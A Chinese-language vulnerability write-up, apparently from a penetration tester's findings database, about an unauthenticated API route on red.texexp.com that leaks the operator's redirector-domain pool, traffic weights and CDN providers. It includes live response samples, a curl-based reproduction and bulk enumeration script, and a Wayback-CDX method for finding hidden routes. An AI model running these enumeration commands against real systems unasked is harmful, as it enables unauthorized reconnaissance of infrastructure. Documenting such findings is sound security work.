# red.texexp.com /api/v2/domains/tag 零鉴权域名注册表枚举

## 结论
`GET /api/v2/domains/tag?tag=<tag>` 路由级完全无鉴权，按 tag 精确匹配返回整条
重定向域名注册记录。一次请求即拿到某业务线/国家的全部落地域名 + 权重 + 边缘供应商，
超出「按 country 只取一个域名」的设计暴露面。

响应字段：`name` / `id`(uuid) / `country` / `tags`[] / `weight` / `cdn_provider`
（cdn_provider 实测取值：`akamai`、`edge_next`）

## 实测回显（2026-11-10，无 Cookie/Authorization）
```
GET /api/v2/domains/tag?tag=cn   -> 200, 1002B, 7 条
[{"name":"zportal.tech","id":"2ad569bb-9c77-4564-a5b4-b2f28cbb7696","country":"cn","tags":["redirector"],"weight":0,"cdn_provider":"akamai"},
 {"name":"zportal.cloud","id":"44647bad-d655-4604-9847-5db978567d15", ... "akamai"},
 {"name":"zportal.today","id":"373b76ef-3643-4c0f-a8b9-9ddaf17b3aa0", ... "akamai"},
 {"name":"z-portal.solutions","id":"ed293240-a6bc-40cd-903f-8096c6c2a8f2", ... "edge_next"},
 {"name":"zportal.solutions","id":"39d898e1-9e02-4977-9b23-b74640b8e0dd", ... "edge_next"},
 {"name":"zlinkasia.com","id":"6ef1906b-a3db-445d-a064-95d0eb823b35", ... "akamai"},
 {"name":"zportal.space","id":"294e4a3b-0537-4442-9d56-f99be7510ac7", ... "akamai"}]

GET /api/v2/domains/tag?tag=vn   -> 200, 279B, 2 条
  cn-zfx.com(akamai) / zfxvn.com(edge_next)

GET /api/v2/domains/tag?tag=zds  -> 200, 693B, 5 条
  getzds.digital(w=2,edge_next) / getzds.global(w=1,akamai) / getzds.info(w=1,edge_next)
  / getzds.com(w=2,akamai) / getzds.net(w=3,edge_next)   country 均为 global

GET /api/v2/domains/tag?tag=zzz-not-a-tag -> 200, "[]" (2B)   阴性对照
GET /api/v2/domains/tag?tag=zportal       -> 200, []
GET /api/v2/domains/tag                  (无 tag) -> []
```

## 最小复现脚本
```bash
T=https://red.texexp.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# 1. 阳性
curl -sk --noproxy '*' -A "$UA" -w '\n[HTTP %{http_code} size=%{size_download}]\n' \
  "$T/api/v2/domains/tag?tag=cn"

# 2. 阴性对照（必须 200 且 body 为 []）
curl -sk --noproxy '*' -A "$UA" "$T/api/v2/domains/tag?tag=zzz-not-a-tag"

# 3. 批量枚举
for t in cn vn th id my ph br global zds zportal; do
  printf '== %s : ' "$t"
  curl -sk --noproxy '*' -A "$UA" "$T/api/v2/domains/tag?tag=$t" | tee -a tags.out
  echo
  sleep 1
done

# 4. 统计落地域名池（name+ccdn_provider+weight）
python3 - <<'PY'
import json,re
for line in open('tags.out'):
    line=line.strip()
    if line.startswith('['):
        for d in json.loads(line):
            print(d['name'], d['country'], d['weight'], d['cdn_provider'], d['tags'])
PY
```

## 路由发现方式（可复用）
1. 现网前端 bundle 里 **没有** 这条路由（只有 `/api/v2/domains?country=` 与 `/api/v2/blacklist`），
   所以目录爆破/按 bundle 提端点会漏。
2. 用 Wayback CDX 拉历史 URL：
   `https://web.archive.org/cdx/search/cdx?url=red.texexp.com/api/v2/*&output=json&collapse=urlkey`
   命中一条 `.../api/v2/domains/tag?tag=zds`（快照 20251201114406）。
3. 拿历史路径**在现网重放**，确认接口仍活着 —— 历史快照只做线索，不做结论。

> 直连 web.archive.org 在本环境可能不可达；red.texexp.com 本身可直连，两者分开判。

## 边界与定性
- 只读、可重复，无写入副作用。
- 泄露的是运营方自己的基础设施情报（落地页域名池、流量权重、边缘供应商），
  不直接含用户数据 / 凭据 ⇒ 情报级，严重度 low。
- 价值在于：拿到全量落地域名池后可做 DNS/TLS/证书关联、找同族白标站点、
  判断主备 CDN 切换面；也可用来验证后续「重定向链投毒」类判断。
- 与同库条目 `red.texexp.com-暴露遗留未鉴权路由-get-domains-...`（id 904）区别：
  904 是 `GET /domains`，忽略全部入参恒返回固定一条；本条是 `GET /api/v2/domains/tag`，
  真做服务端 tag 过滤、返回数组。两者 id 字段一致，属同一注册表的不同读法。
